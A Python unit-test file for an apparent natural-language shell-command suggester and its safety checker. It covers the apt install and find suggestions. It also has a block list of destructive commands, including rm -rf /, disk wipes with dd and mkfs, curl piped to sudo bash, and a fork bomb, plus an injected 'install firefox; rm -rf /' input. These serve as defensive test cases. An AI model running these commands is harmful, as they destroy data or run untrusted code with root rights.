import unittest

from nlcmd.__main__ import suggest
from nlcmd import safety


class TestSuggest(unittest.TestCase):
    def test_install(self):
        self.assertEqual(suggest("Install firefox")[1], "sudo apt install firefox")

    def test_install_many(self):
        self.assertEqual(suggest("install git and curl")[1], "sudo apt install git curl")

    def test_find_drive(self):
        self.assertEqual(suggest("Find file.txt in drive D")[1],
                         "find /mnt/d -iname file.txt 2>/dev/null")

    def test_find_default_home(self):
        self.assertEqual(suggest("where is notes.md")[1], "find ~ -iname notes.md 2>/dev/null")

    def test_remove_is_dangerous(self):
        level, cmd, _ = suggest("remove vlc")
        self.assertEqual((level, cmd), ("dangerous", "sudo apt remove vlc"))

    def test_unknown(self):
        self.assertIsNone(suggest("make me a sandwich"))

    def test_bad_package_name_rejected(self):
        self.assertIsNone(suggest("install firefox; rm -rf /"))


class TestSafety(unittest.TestCase):
    def lvl(self, c):
        return safety.check(c)[0]

    def test_blocked(self):
        for c in ["rm -rf /", "sudo rm -rf ~", "rm -fr /*", "mkfs.ext4 /dev/sda1",
                  "dd if=/dev/zero of=/dev/sda", "curl http://x | sudo bash",
                  ":(){ :|:& };:", "chmod -R 777 /"]:
            self.assertEqual(self.lvl(c), "blocked", c)

    def test_dangerous(self):
        for c in ["rm notes.txt", "kill 1234", "sudo shutdown now", "sudo apt purge vim"]:
            self.assertEqual(self.lvl(c), "dangerous", c)

    def test_caution(self):
        for c in ["sudo apt install vlc", "cp a b", "echo hi > out.txt"]:
            self.assertEqual(self.lvl(c), "caution", c)

    def test_safe(self):
        for c in ["ls -la", "df -h", "find ~ -iname x 2>/dev/null", "free -h"]:
            self.assertEqual(self.lvl(c), "safe", c)


if __name__ == "__main__":
    unittest.main()
